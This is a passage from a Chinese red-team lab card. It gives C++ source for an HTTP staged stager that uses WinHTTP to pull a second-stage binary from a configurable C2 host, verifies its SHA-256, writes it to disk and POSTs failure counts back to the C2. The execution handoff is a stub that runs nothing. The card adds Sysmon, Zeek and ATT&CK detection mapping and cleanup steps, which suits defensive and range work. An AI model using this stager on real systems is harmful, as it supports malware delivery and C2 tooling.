    ~Sha256Rolling() {                                             // 异常路径也保证释放 CNG 句柄
        if (hash) BCryptDestroyHash(hash);
        if (alg) BCryptCloseAlgorithmProvider(alg, 0);
    }
    Sha256Rolling(const Sha256Rolling&) = delete;                  // 禁止拷贝避免双重释放
    Sha256Rolling& operator=(const Sha256Rolling&) = delete;
    void update(const BYTE* data, size_t len) {                    // 每读入一块即滚动更新摘要
        if (!len) return;                                          // 零长度块不喂入
        NTSTATUS st = BCryptHashData(hash, const_cast<PUCHAR>(data), static_cast<ULONG>(len), 0);
        if (!BCRYPT_SUCCESS(st)) throw CardError(2, "E_INTERNAL", "BCryptHashData failed");
    }
    void finish(uint8_t out[32]) {                                 // 结束哈希并输出 32 字节摘要
        NTSTATUS st = BCryptFinishHash(hash, out, 32, 0);
        if (!BCRYPT_SUCCESS(st)) throw CardError(2, "E_INTERNAL", "BCryptFinishHash failed");
    }
};
```
条件：见卡头前提；链接 `bcrypt.lib`，使用 Windows 自带 CNG SHA-256 实现，无第三方加密库；`<EXPECTED_SHA256>` 须在配置阶段已校验为 64 位小写十六进制并解成 32 字节。
检测/噪声：无独立可观测行为，随拉取流程触发；CNG 算法提供者初始化不产生网络或磁盘事件，由主流程统一记录校验结果。

### 9. WinHttpReadData 循环、超限截断与摘要校验

本段实现 `read_and_verify`：按 64 KiB 分块调用 `WinHttpReadData` 累加长度并同步喂入 `Sha256Rolling`，超出 `<MAX_STAGE2_BYTES>` 时只接受上限内的前缀、记 `E_FRAME` 并整块丢弃缓冲；读完后核对 `Content-Length` 与实际长度、执行 `BCryptFinishHash` 与 `ct_equal32`。校验通过时缓冲 `buf` 与长度可供后续落盘与交接使用。

```cpp
// HTTP分阶段stager.cpp 第 9/12 段：WinHttpReadData 循环、超限截断与摘要校验
// read_and_verify：循环读入响应体并滚动计算 SHA-256；输入 Cfg、请求句柄、声明长度与期望摘要，
// 输出通过校验的 buf；失败时 buf 保持待丢弃状态，由调用方清空。
// 失败分支：读流错误 E_NET/E_TIMEOUT(2, 可重试)；超限截断或长度不符 E_FRAME(3)；摘要不符 E_VERIFY(3, 可重试)。
static void read_and_verify(const Cfg& c, HANDLE hReq, DWORD declaredLen, bool hasLen,
                            const uint8_t expected[32], std::vector<uint8_t>& buf) {
    buf.clear();                                                   // 每轮重拉前从空缓冲开始
    size_t reserve0 = hasLen ? static_cast<size_t>(declaredLen) : kReadChunk;
    buf.reserve(std::min<size_t>(reserve0, c.max_bytes));          // 按声明长度或单块预分配，不预分配超限内存
    Sha256Rolling sha;                                             // 打开算法提供者并创建滚动哈希
    BYTE chunk[kReadChunk];
    for (;;) {
        DWORD got = 0;
        if (!WinHttpReadData(hReq, chunk, sizeof(chunk), &got))
            check_winhttp(FALSE, "WinHttpReadData");               // 收发中途断开/超时按可重试错误抛出
        if (got == 0) break;                                       // got==0 表示响应体读完
        size_t remain = static_cast<size_t>(c.max_bytes) - buf.size();
        size_t take = (static_cast<size_t>(got) <= remain) ? got : remain;
        sha.update(chunk, take);                                   // 只把被接受的前缀喂入滚动哈希
        buf.insert(buf.end(), chunk, chunk + take);                // 累加到内存缓冲
        log_event(0, "DEBUG", "stage2.chunk", 0, "accepted one read chunk",
                  "", c.host + ":" + std::to_string(c.port), static_cast<int>(take));
        if (take < got) {                                          // 超限截断：不读剩余字节，整块判废
            log_event(2, "WARN", "stage2.length_rejected", 3,
                      "stream exceeded MAX_STAGE2_BYTES; truncated at limit and discarded",
                      "E_FRAME: stream exceeds limit", c.host + ":" + std::to_string(c.port),
                      static_cast<int>(buf.size()));
            throw CardError(3, "E_FRAME", "stream truncated at MAX_STAGE2_BYTES", false);
        }
    }
    if (buf.empty()) throw CardError(3, "E_FRAME", "empty stage2 body", true);
    if (hasLen && buf.size() != static_cast<size_t>(declaredLen)) {
        log_event(2, "WARN", "stage2.length_mismatch", 3,
                  "Content-Length differs from received byte count",
                  "E_FRAME: declared " + std::to_string(declaredLen) +
                  " got " + std::to_string(buf.size()), c.host + ":" + std::to_string(c.port),
                  static_cast<int>(buf.size()));
        throw CardError(3, "E_FRAME", "Content-Length mismatch", true);
    }
    uint8_t digest[32];
    sha.finish(digest);                                            // BCryptFinishHash 输出最终摘要
    if (!ct_equal32(digest, expected)) {
        log_event(2, "WARN", "stage2.hash_mismatch", 3,
                  "SHA-256 mismatch: got=" + hex8(digest) + " expected=" + hex8(expected),
                  "E_VERIFY: digest mismatch", c.host + ":" + std::to_string(c.port),
                  static_cast<int>(buf.size()));
        throw CardError(3, "E_VERIFY", "SHA-256 mismatch", true);   // 丢弃缓冲并重拉
    }
    log_event(1, "INFO", "stage2.verified", 0,
              "SHA-256 verified: sha256_prefix=" + hex8(digest),
              "", c.host + ":" + std::to_string(c.port), static_cast<int>(buf.size()));
}
```
条件：见卡头前提；单块缓冲为 64 KiB，总长度上限 `<MAX_STAGE2_BYTES>`；超限分支按要求截断至上限后整块丢弃，不进入落盘与交接。
检测/噪声：单次 GET 的可观测字节总量由响应体决定，Zeek `files.log`/Suricata `fileinfo` 在明文 HTTP 或 TLS 解密条件下可见响应大小与 SHA-256；`stage2.chunk` 仅在 `DEBUG` 级别输出。

### 10. 单次拉取编排与缓冲丢弃

本段实现 `fetch_once`，把第 6–9 段串成一次完整 GET 拉取：局部 `HttpHandle` 在函数退出（含异常）时按逆序关闭，失败时清空 `buf` 并记 `stage2.buffer_discarded`，成功时 `buf` 中即为通过长度与 SHA-256 校验的自备测试第二阶段字节。

```cpp
// HTTP分阶段stager.cpp 第 10/12 段：单次拉取编排与缓冲丢弃
// fetch_once：完成一次 GET 拉取与校验；输入 Cfg 与 32 字节期望摘要，输出通过校验的 buf。
// 失败分支：任一步抛出 CardError 时清空 buf 并记 stage2.buffer_discarded，句柄由 HttpHandle 析构回收。
static void fetch_once(const Cfg& c, const uint8_t expected[32], std::vector<uint8_t>& buf) {
    HttpHandle sess, conn, req;                                    // 逆序声明，析构按 req -> conn -> sess
    try {
        open_request(c, sess, conn, req);                          // WinHttpOpen/Connect/OpenRequest
        DWORD declaredLen = 0;
        bool hasLen = false;
        send_and_check_headers(c, req.h, declaredLen, hasLen);     // SendRequest/ReceiveResponse/QueryHeaders
        read_and_verify(c, req.h, declaredLen, hasLen, expected, buf); // ReadData 循环 + 滚动 SHA-256
    } catch (const CardError&) {
        buf.clear();                                               // 失败缓冲一律丢弃，不落盘、不交接
        buf.shrink_to_fit();                                       // 释放大块内存，避免重拉期叠加占用
        log_event(2, "WARN", "stage2.buffer_discarded", 3,
                  "in-memory buffer discarded after failed fetch", "",
                  c.host + ":" + std::to_string(c.port), 0);
        throw;                                                     // 保留原始退出码、短码与 retryable
    }
    req.reset(); conn.reset(); sess.reset();                       // 成功路径也显式关闭三层句柄
}
```
条件：见卡头前提；本段不分配可执行内存，不调用任何执行 API；每次尝试都重建三层 WinHTTP 句柄，不复用可能处于错误状态的连接。
检测/噪声：失败与成功分支都在同端口产生一次完整 TLS GET；`stage2.buffer_discarded` 是内存丢弃日志，对应主机侧不产生 `<STAGE2_PATH>` 写入事件。

### 11. 重试循环、缓冲丢弃与失败计数上报回 C2

本段实现 `report_failure`（best-effort HTTPS POST 上报失败计数）与 `fetch_stage2`（最多 `1 + <MAX_FETCH_RETRIES>` 次尝试）。不可重试错误（如 `Content-Length` 超限、TLS 校验失败）或尝试耗尽时按最后一次 `CardError` 退出；每次失败都上报计数，上报自身失败只记 WARN，不影响主流程退出码。

```cpp
// HTTP分阶段stager.cpp 第 11/12 段：重试循环、缓冲丢弃与失败计数上报回 C2
// report_failure：向同主机 /api/v1/stage2/report best-effort POST 失败计数；输入 Cfg、累计失败数与短码。
// 无返回值；任何上报异常都在内部吞掉并记 report.failed，绝不改变主流程退出码。
static void report_failure(const Cfg& c, uint32_t failures, const char* shortCode) {
    try {
        std::string body = "{\"event\":\"stage2.fetch.failed\",\"failures\":" +
                           std::to_string(failures) + ",\"err\":\"" + jesc(shortCode) + "\"}";
        HttpHandle sess, conn, req;
        sess.reset(WinHttpOpen(kAgent, WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,
                               WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0));
        if (!sess.h) throw CardError(2, "E_NET", "report WinHttpOpen failed");
        conn.reset(WinHttpConnect(sess.h, to_wide(c.host).c_str(), c.port, 0));
        if (!conn.h) throw CardError(2, "E_NET", "report WinHttpConnect failed");
        req.reset(WinHttpOpenRequest(conn.h, L"POST", to_wide(kReportPath).c_str(), nullptr,
                                     WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES,
                                     WINHTTP_FLAG_SECURE));
        if (!req.h) throw CardError(2, "E_NET", "report WinHttpOpenRequest failed");
        DWORD t = std::min<uint32_t>(c.timeout_ms, 3000);          // 上报超时不超过 3 秒
        WinHttpSetOption(req.h, WINHTTP_OPTION_CONNECT_TIMEOUT, &t, sizeof(t));
        WinHttpSetOption(req.h, WINHTTP_OPTION_RECEIVE_TIMEOUT, &t, sizeof(t));
        if (!WinHttpSendRequest(req.h, L"Content-Type: application/json\r\n", -1,
                                reinterpret_cast<LPVOID>(const_cast<char*>(body.data())),
                                static_cast<DWORD>(body.size()), static_cast<DWORD>(body.size()), 0))
            throw CardError(2, "E_NET", "report WinHttpSendRequest failed");
        if (!WinHttpReceiveResponse(req.h, nullptr)) throw CardError(2, "E_NET", "report no response");
        DWORD status = 0, len = sizeof(status);
        WinHttpQueryHeaders(req.h, WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER,
                            WINHTTP_HEADER_NAME_BY_INDEX, &status, &len, WINHTTP_NO_HEADER_INDEX);
        BYTE discard[1024]; DWORD got = 0;
        while (WinHttpReadData(req.h, discard, sizeof(discard), &got) && got != 0) {} // 排空小响应体
        log_event(1, "INFO", "report.sent", 0,
                  "failure count reported: failures=" + std::to_string(failures) +
                  " status=" + std::to_string(status),
                  "", c.host + ":" + std::to_string(c.port), static_cast<int>(body.size()));
    } catch (...) {
        log_event(2, "WARN", "report.failed", 0,
                  "best-effort failure report not delivered: failures=" + std::to_string(failures),
                  "", c.host + ":" + std::to_string(c.port));
    }
}
// fetch_stage2：按 <MAX_FETCH_RETRIES> 重拉并每次丢弃缓冲、上报失败计数；输入 Cfg 与期望摘要，输出 buf。
// 失败分支：不可重试错误或尝试耗尽时重抛最后一次 CardError，由 main 记录 fatal 并返回 1–4。
static void fetch_stage2(const Cfg& c, const uint8_t expected[32], std::vector<uint8_t>& buf) {
    const uint32_t total = c.retries + 1;                          // 首次 + 最多 MAX_FETCH_RETRIES 次重拉
    uint32_t failures = 0;
    for (uint32_t attempt = 0; attempt < total; ++attempt) {
        try {
            fetch_once(c, expected, buf);                          // 成功则 buf 已通过摘要校验
            return;
        } catch (const CardError& e) {
            ++failures;                                            // 累计失败次数用于上报 C2
            buf.clear(); buf.shrink_to_fit();                      // 再次确认缓冲已丢弃
            log_event(2, "WARN", "stage2.buffer_discarded", e.code,
                      "buffer discarded; total failures=" + std::to_string(failures),
                      (std::string(e.shortCode) + ": " + e.detail).c_str(),
                      c.host + ":" + std::to_string(c.port), 0);
            report_failure(c, failures, e.shortCode);              // 失败计数上报回 C2（best-effort）
            if (!e.retryable || attempt + 1 >= total) {
                log_event(3, "ERROR", "fetch.exhausted", e.code,
                          "stage2 fetch stopped: failures=" + std::to_string(failures) +
                          " attempts=" + std::to_string(attempt + 1),
                          (std::string(e.shortCode) + ": " + e.detail).c_str(),
                          c.host + ":" + std::to_string(c.port), 0);
                throw;                                             // 按最后一次短码与退出码结束
            }
            DWORD wait = std::min<DWORD>(200u * (attempt + 1), 2000u); // 200ms 起线性退避，上限 2s
            log_event(1, "INFO", "retry.backoff", 0,
                      "discard buffer and refetch: attempt " + std::to_string(attempt + 2) +
                      "/" + std::to_string(total),
                      "", c.host + ":" + std::to_string(c.port), 0, static_cast<int>(wait));
            Sleep(wait);                                           // 退避避免在靶场服务端形成密集重试
        }
    }
}
```
条件：见卡头前提；上报端点 `/api/v1/stage2/report` 是卡内自建测试服务上的 best-effort 接口，不引入 D04 鉴权令牌，不写真实 C2 地址；上报请求同样使用 `WINHTTP_FLAG_SECURE` 与测试 CA 校验。
检测/噪声：每次失败在靶场服务端产生一次额外 POST `/api/v1/stage2/report`，网络侧可见「一次大 GET + 若干小 POST」的序列；`report.sent`/`report.failed` 为程序自产日志，上报内容只有失败计数与错误短码，不含载荷或凭据。

### 12. 落盘 `<STAGE2_PATH>`、执行单元交接桩、run 编排与 main

本段实现 `write_stage2`（创建父目录、全量写入并 `FlushFileBuffers`）、`handoffToExecutionUnit`（只接收缓冲与长度并记日志，不含任何执行逻辑）、`run`（按序编排配置、自检、拉取、落盘与交接）与 `main`（统一捕获 `CardError` 与标准异常并输出 `fatal` 后返回 D02 退出码）。

```cpp
// HTTP分阶段stager.cpp 第 12/12 段：落盘、执行单元交接桩、run 编排与 main
// ensure_parent_dir：为 <STAGE2_PATH> 创建单层父目录；已存在或无需创建时返回，拒绝访问按 E_PERM 抛出。
static void ensure_parent_dir(const std::string& path) {
    size_t pos = path.find_last_of("/\\");
    if (pos == std::string::npos || pos == 0) return;              // 当前目录下文件名无需建目录
    std::wstring dir = to_wide(path.substr(0, pos));
    if (!CreateDirectoryW(dir.c_str(), nullptr)) {
        DWORD e = GetLastError();
        if (e == ERROR_ALREADY_EXISTS) return;                     // 目录已存在属正常情况
        if (e == ERROR_ACCESS_DENIED) throw CardError(4, "E_PERM", "create parent dir denied");
        throw CardError(2, "E_INTERNAL", "create parent dir failed: " + win_err(e));
    }
}
// write_stage2：把已校验缓冲写入 <STAGE2_PATH> 并刷新；输入 Cfg 与 buf，无返回值。
// 失败分支：创建/写入/刷新被拒 E_PERM(4)，其他 IO 错误 E_INTERNAL(2)；失败不进入交接。
static void write_stage2(const Cfg& c, const std::vector<uint8_t>& buf) {
    ensure_parent_dir(c.stage2_path);                              // 父目录缺失时先创建
    HANDLE h = CreateFileW(to_wide(c.stage2_path).c_str(), GENERIC_WRITE, 0, nullptr,
                           CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) {
        DWORD e = GetLastError();
        throw CardError(e == ERROR_ACCESS_DENIED ? 4 : 2,
                        e == ERROR_ACCESS_DENIED ? "E_PERM" : "E_INTERNAL",
                        "CreateFileW(stage2) failed: " + win_err(e));
    }
    size_t off = 0;
    while (off < buf.size()) {
        DWORD written = 0;
        DWORD want = static_cast<DWORD>(std::min<size_t>(buf.size() - off, kReadChunk));
        if (!WriteFile(h, buf.data() + off, want, &written, nullptr) || written != want) {
            DWORD e = GetLastError(); CloseHandle(h);              // 写失败先关句柄再抛错
            throw CardError(e == ERROR_ACCESS_DENIED ? 4 : 2,
                            e == ERROR_ACCESS_DENIED ? "E_PERM" : "E_INTERNAL",
                            "WriteFile(stage2) failed: " + win_err(e));
        }
        off += written;                                            // 累加已写字节直到全量落盘
    }
    if (!FlushFileBuffers(h)) { DWORD e = GetLastError(); CloseHandle(h);
        throw CardError(4, "E_PERM", "FlushFileBuffers failed: " + win_err(e)); }
    CloseHandle(h);
    log_event(1, "INFO", "stage2.write_ok", 0, "stage2 written to path",
              "", "", static_cast<int>(buf.size()));
}
// handoffToExecutionUnit：执行单元的边界桩；只接收内存缓冲与长度，不执行、不创建新进程、不分配可执行页。
// 输入为已通过 SHA-256 校验的 buf 与 len；输出仅一条交接日志；无失败分支。
static void handoffToExecutionUnit(const std::vector<uint8_t>& buf, size_t len) {
    (void)buf;                                                     // 故意不读取内容，避免任何执行语义
    log_event(1, "INFO", "stage2.handoff", 0,
              "buffer and length handed to execution unit stub (no execution performed)",
              "", "", static_cast<int>(len));
}
// run：主流程编排；先解析命令行与四层配置，再按 --selftest 分支只读退出或执行拉取、落盘与交接。
// 返回值：--help/--selftest/完整成功路径均为 0；失败以 CardError 抛出并由 main 返回 1–4。
static int run(int argc, char** argv) {
    Args a = parse_args(argc, argv);
    if (a.help) {
        std::printf("usage: HTTP分阶段stager.exe [--config <path>] [--c2-host <host>] [--c2-port <port>] "
                    "[--uri-stage2 <uri>] [--expected-sha256 <64hex>] [--max-stage2-bytes <n>] "
                    "[--max-fetch-retries <n>] [--stage2-path <path>] [--log-level <level>] "
                    "[--timeout-ms <ms>] [--selftest] [--help]\n");
        return 0;                                                  // --help 不读取配置、不建连
    }
    Cfg c = load_config(a);                                        // 合并四层配置并设置日志阈值
    if (c.selftest) { run_selftest(c); return 0; }                 // 只读自检：不建连、不哈希、不写盘
    uint8_t expected[32];
    hex_to_bytes(c.expected, expected);                            // 十六进制摘要转 32 字节
    std::vector<uint8_t> buf;
    fetch_stage2(c, expected, buf);                                // 拉取、校验、失败重拉与上报
    write_stage2(c, buf);                                          // 通过后写入 <STAGE2_PATH>
    handoffToExecutionUnit(buf, buf.size());                       // 仅交接内存缓冲与长度
    return 0;                                                      // E_OK
}
// main：程序入口；统一捕获 CardError、std::exception 与未知异常，写 fatal 并返回 D02 退出码 0–4。
int main(int argc, char** argv) {
    try { return run(argc, argv); }
    catch (const CardError& e) {
        log_event(3, "ERROR", "fatal", e.code, "aborted",
                  (std::string(e.shortCode) + ": " + e.detail).c_str());
        return e.code;                                             // 透传 1–4 与短码
    } catch (const std::exception& e) {
        log_event(3, "ERROR", "fatal", 2, "aborted: unexpected exception", e.what());
        return 2;                                                  // E_INTERNAL
    } catch (...) {
        log_event(3, "ERROR", "fatal", 2, "aborted: unknown exception");
        return 2;                                                  // 未知异常不泄漏内容
    }
}
```
条件：见卡头前提；`<STAGE2_PATH>` 父目录须可在当前用户权限下创建，落盘文件不带可执行属性；执行单元交接桩不执行任何代码。
检测/噪声：成功落盘产生 Sysmon 11（FileCreate，`TargetFilename` 为 `<STAGE2_PATH>`）与文件哈希，落盘后单独启动自备测试程序时产生 Sysmon 1（ProcessCreate）；本卡自身不产生进程创建事件，`stage2.handoff` 只记录交接字节数。

## 预期行为与失败分支

正常链路：靶场在 `127.0.0.1:8443` 启动自建 HTTPS 测试服务，在 `<URI_STAGE2>` 提供自备测试第二阶段二进制，测试 CA 已临时导入 `Cert:\CurrentUser\Root`；把该文件的 SHA-256 写入 `cskf.json` 的 `expected_sha256`。程序先执行 `--selftest` 核对配置，再完成 `WinHttpOpen → WinHttpConnect → WinHttpOpenRequest(GET, ..., WINHTTP_FLAG_SECURE) → WinHttpSetOption 超时 → WinHttpSendRequest → WinHttpReceiveResponse → WinHttpQueryHeaders(WINHTTP_QUERY_STATUS_CODE)`（须 200 且 `Content-Length` ≤ `<MAX_STAGE2_BYTES>`）→ `WinHttpReadData` 循环读入缓冲并滚动 `BCryptOpenAlgorithmProvider/BCryptCreateHash/BCryptHashData/BCryptFinishHash` → `ct_equal32` 与 `<EXPECTED_SHA256>` 比较；通过后写 `<STAGE2_PATH>`、把缓冲与长度交给 `handoffToExecutionUnit` 桩并返回 0。任何失败分支都丢弃内存缓冲、把失败计数 best-effort POST 到 `/api/v1/stage2/report`；「下载后短时间出现新进程」须由靶场编排者另行启动自备测试程序复现，本卡不执行第二阶段。

| 情况 | 程序行为 | 退出码 | 短码/日志 |
| --- | --- | --- | --- |
| `--help` | 打印用法，不解析配置、不建连、不写盘 | 0 | `E_OK` |
| `--selftest` | 只做四层配置合并、格式与范围校验，`stdout` 输出 `selftest ok: ... no_network=1 no_write=1`；不调用 WinHTTP、BCrypt 或写文件 | 0 | `E_OK`（`selftest.ok`） |
| 正常 200 + 摘要一致 | 缓冲与长度校验通过 → `CreateFileW`/`WriteFile`/`FlushFileBuffers` 写 `<STAGE2_PATH>` → 交接桩收下长度但不执行 | 0 | `E_OK`（`stage2.verified`、`stage2.write_ok`、`stage2.handoff`） |
| 无 `Content-Length`（分块传输） | 跳过预判，进入 `WinHttpReadData` 循环，仍受 `<MAX_STAGE2_BYTES>` 上限与摘要校验约束 | 0（通过时） | `E_OK`（`stage2.verified`） |
| `Content-Length` 超 `<MAX_STAGE2_BYTES>` | 立即拒绝，不进入读循环、不重试、不写盘；失败计数上报 | 3 | `E_FRAME`（`stage2.length_rejected`、`report.sent`） |
| 流式读取超出 `<MAX_STAGE2_BYTES>` | 截断到上限、只喂入被接受前缀，整块丢弃缓冲且不重试；失败计数上报 | 3 | `E_FRAME`（`stage2.length_rejected`、`stage2.buffer_discarded`） |
| `Content-Length` 与实际接收字节数不等 | 丢弃缓冲并重拉 ≤`<MAX_FETCH_RETRIES>`；耗尽后按最后一次失败退出 | 3 | `E_FRAME`（`stage2.length_mismatch`、`fetch.exhausted`） |
| SHA-256 与 `<EXPECTED_SHA256>` 不符（含全零占位摘要） | `ct_equal32` 判不等，丢弃缓冲并重拉 ≤`<MAX_FETCH_RETRIES>`；耗尽退出 3 | 3 | `E_VERIFY`（`stage2.hash_mismatch`、`fetch.exhausted`） |
| HTTP 404 | 丢弃缓冲并重拉 ≤`<MAX_FETCH_RETRIES>`；耗尽按 `E_NOT_FOUND` 退出 1 | 1 | `E_NOT_FOUND`（`http.status`、`fetch.exhausted`） |
| HTTP 401/403 或其他非 200（413 除外） | 每次失败丢弃缓冲并上报；413 立即按 `E_FRAME` 退出 3，其他耗尽按 `E_INTERNAL` 退出 2 | 2 或 3 | `E_AUTH` / `E_INTERNAL` / `E_FRAME` |
| 连接被拒、DNS 失败、连接重置、收发中途断开 | 按 `E_NET` 计入失败并退避重拉；耗尽按 `E_NET` 退出 2 | 2 | `E_NET`（`stage2.buffer_discarded`、`retry.backoff`） |
| 请求或等待响应超时（`ERROR_WINHTTP_TIMEOUT` 12002） | 按 `E_TIMEOUT` 计入失败并重拉；耗尽按 `E_TIMEOUT` 退出 2 | 2 | `E_TIMEOUT`（`fetch.exhausted`） |
| TLS 证书不受信或 SAN 不含 `<C2_HOST>`（12175） | 不设置忽略校验开关，按 `E_VERIFY` 立即停止，不重拉；失败计数 best-effort 上报 | 3 | `E_VERIFY`（`fatal`） |
| 写 `<STAGE2_PATH>` 被拒、父目录创建被拒或刷新失败 | 不调用交接桩，按权限错误退出 | 4 | `E_PERM`（`fatal`） |
| 未知参数、缺值、端口/上限/重试/超时越界、主机/URI/摘要/路径格式非法、显式配置文件不存在 | 配置阶段立即退出，不建连 | 1 | `E_ARG`（`fatal`） |
| JSON 语法错、BOM、非 UTF-8、重复键、顶层非对象、超 1 MiB、尾随内容 | 文件层拒绝 | 3 | `E_JSON`（`fatal`） |
| JSON 字段类型不符（如 `c2_port` 为字符串） | 合并阶段拒绝 | 3 | `E_VERIFY`（`fatal`） |
| 失败计数上报 `/api/v1/stage2/report` 本身失败 | 只记 `report.failed` 告警，不改变主流程退出码 | 不变 | `report.failed`（WARN） |

## 对应检测观测

以下观测点按清单行要求、库内 [C2 流量与协议特征检测映射](../../C2流量与协议特征/检测映射.md) 第 2.4 节「Stager / 分阶段下载」与第 3.2–3.4 节、[网络检测与协议日志检测映射](../../../../检测响应/检测工程与证据/网络检测与协议日志/检测映射.md)「明文 HTTP 载荷投递与 C2（T1071.001 / T1105）」「加密 HTTPS/TLS C2 信标」行、[Sysmon 日志采集 README](../../../../检测响应/Sysmon日志采集/README.md) 与 [控制通道审计隔离与停止条件](../../控制通道审计隔离与停止条件.md) 整理；本卡仅做静态撰写与文档核对，未在实机采集事件，成品规则名与阈值**写卡时回填**。

- **单次 GET 下载可执行体后短时间出现新进程**：这是清单行要求的核心关联判据。本卡在 `<URI_STAGE2>` 以单次 GET 拉回自备测试第二阶段二进制并写入 `<STAGE2_PATH>`，随后由靶场编排者另行启动该测试文件；防守侧按「同一进程先产生文件创建、随后该文件在短时间窗内成为 `ProcessCreate` 的 `Image`」关联（例如 Sysmon 11 的 `TargetFilename` 与 Sysmon 1 的 `Image` 相同、`ProcessGuid`/`ParentImage` 指向下载进程或后续启动链）。单看新进程或单看一个落地文件都不能定性，需同时结合父进程命令行、下载进程与文件哈希。对应成品规则名与关联时间窗**写卡时回填**。
- **Sysmon 11（FileCreate）与文件哈希**：成功分支 `CreateFileW(<STAGE2_PATH>, ..., CREATE_ALWAYS, ...)` 产生 Sysmon 事件 ID 11（`FileCreate`），关注 `Image`、`ProcessGuid`、`ProcessId`、`TargetFilename`、`CreationUtcTime` 与 `Hashes`（若配置启用哈希计算；Sysmon 11 的 `Hashes` 字段是否在目标版本提供以实际 manifest 为准）。对 `<STAGE2_PATH>` 计算 SHA-256 应与 `<EXPECTED_SHA256>` 一致，可与 C2 分发日志中该测试文件的哈希做比对；失败分支不产生该文件创建事件。Sysmon 11 对合法安装器、更新程序同样命中，误报较高，必须结合来源进程与网络事件。
- **Sysmon 1（ProcessCreate）与 22（DnsQuery）**：下载进程自身启动时产生 Sysmon 1（`Image`、`CommandLine`、`ParentImage`、`Hashes`）与安全日志 4688（含命令行时）；靶场另行启动自备测试第二阶段文件时再产生一条 `Image=<STAGE2_PATH>` 的 Sysmon 1。当 `<C2_HOST>` 为 `.test` 域名而非 IP 字面量时，WinHTTP 解析产生 Sysmon 22（`DnsQuery`，`QueryName`、`QueryResults`、`Image`、`ProcessId`）；本卡默认 `127.0.0.1` 回环不产生 DNS 查询，不能因缺少事件 22 判无行为。字段与启用条件见 [Sysmon 日志采集 README](../../../../检测响应/Sysmon日志采集/README.md)。
- **Sysmon 3（NetworkConnect）与 WinHTTP ETW**：`WinHttpSendRequest` 触发到 `<C2_HOST>:<C2_PORT>` 的 TCP/TLS 连接；Sysmon 事件 ID 3（`NetworkConnect`，默认未启用，需按目标端口或映像选择性开启）记录 `Image`、`ProcessGuid`、`SourceIp`、`DestinationIp`、`DestinationPort`。WinHTTP 侧可观测 `Microsoft-Windows-WinHTTP` ETW provider 的会话/请求/响应活动（具体事件 ID 与字段名随 Windows 版本变化，**写卡时回填**），以及 `Microsoft-Windows-Schannel`/System 日志中 `Schannel` 源的 TLS 握手事件；重拉分支在短时间窗内出现多条同目标 GET（及失败计数上报的 POST `/api/v1/stage2/report`）。
- **网络侧与 C2 分发日志**：Zeek `ssl.log`（`server_name`、`ja3`、`cipher`）与 `conn.log`（`orig_bytes`/`resp_bytes` 突增的单次下行）、`http.log` 与 `files.log`（`fuid`/`sha256`，在明文 HTTP 或 TLS 解密条件下可见）以及 Suricata `eve.json` 的 `http.uri`/`fileinfo` 可记录 `<URI_STAGE2>` 的 GET 与响应大小；`GET <URI_STAGE2>` 的「一次性大响应体 + 后续小 POST 上报」是可关联的序列。服务端分发日志与客户端 `stage2.verified` / `stage2.write_ok` 按时间与文件哈希对齐，可区分「分发成功但客户端校验拒绝」与「分发失败」。HTTPS 下被动抓包看不到响应体明文，文件哈希须来自端点（Sysmon 11 或落盘文件）而非网络侧，不能把无 `fileinfo` 当作未下载。
- **ATT&CK 回填**：清单行要求回填 `T1105`（Ingress Tool Transfer，<https://attack.mitre.org/techniques/T1105/>，对应从外部 GET 拉回第二阶段二进制并落盘）与 `T1071.001`（Application Layer Protocol: Web Protocols，<https://attack.mitre.org/techniques/T1071/001/>，对应以 HTTPS GET/POST 承载通道流量）。库内衔接材料为 [C2 流量与协议特征检测映射](../../C2流量与协议特征/检测映射.md)（§2.4 Stager / 分阶段下载、§2.2 HTTP(S) / Malleable profile、§3.2 Sigma、§3.3 Suricata、§3.4 Zeek 字段落地）、[网络检测与协议日志检测映射](../../../../检测响应/检测工程与证据/网络检测与协议日志/检测映射.md) 与 [控制通道审计隔离与停止条件](../../控制通道审计隔离与停止条件.md)；库内针对本卡的成品检测规则与精确阈值**写卡时回填**。

## 清理与回滚

- 停止进程：前台测试按 Ctrl+C 结束 `HTTP分阶段stager.exe`；确认无残留时只结束本卡自建测试进程与自建测试服务，不触碰系统进程。
- 删除落盘第二阶段与编译产物：删除 `<STAGE2_PATH>`（默认 `./out/stage2.bin` 及其自建父目录 `./out`）、`HTTP分阶段stager.exe`、`.obj`、重定向的 `stderr` 日志与临时 `cskf.json`；核对仓库中只保留本卡 Markdown，无二进制、日志或配置残留。
- 移除临时信任的测试 CA：用 `Get-ChildItem Cert:\CurrentUser\Root | Where-Object { $_.Subject -like "*cskf-lab-ca*" }` 核对后按指纹 `Remove-Item Cert:\CurrentUser\Root\<CA_THUMBPRINT>` 删除（删除根证书时 Windows 可能弹出确认框）；复验 `Cert:\CurrentUser\Root` 中不再包含测试 CA。本卡不改动机器级 `LocalMachine` 存储；如误导入需管理员按指纹删除并复验。
- 关闭自建测试服务并清理测试证书：停止靶场 HTTPS 服务，删除 `./certs/ca.crt`、`./certs/ca.key`、`./certs/server.crt`、`./certs/server.key` 及自建 `./certs` 目录；不提交任何 `*.key`、`*.crt`、测试二进制或含真实主机信息的配置。
- 清理环境变量：PowerShell `Remove-Item Env:CSKF_*`（或逐个 `Remove-Item Env:CSKF_C2_HOST` 等）、Bash `unset CSKF_CONFIG CSKF_C2_HOST CSKF_C2_PORT CSKF_URI_STAGE2 CSKF_EXPECTED_SHA256 CSKF_MAX_STAGE2_BYTES CSKF_MAX_FETCH_RETRIES CSKF_STAGE2_PATH CSKF_LOG_LEVEL`；复验新开的普通会话中无残留 `CSKF_*` 变量。
- 复验：确认 `<C2_HOST>:<C2_PORT>` 不再监听（`netstat -ano | findstr 8443` 或 `Get-NetTCPConnection -LocalPort 8443` 无结果），确认 `<STAGE2_PATH>` 不存在、测试 CA 已移除、临时采集配置（Sysmon/ETW 会话）与测试前一致；若为采集临时启用 Sysmon 事件 3/11 或 ETW 会话，用备份配置恢复并删除采集到的 `.evtx`/`.etl` 副本。

## 来源与许可

### 库内文件

- [数据契约](../../../../../项目文档/数据契约.md)：卡头 7 字段、代码单元分段、收尾四节与写入边界。
- [写作规范](../../../../../项目文档/写作规范.md)：写法与详尽注释要求。
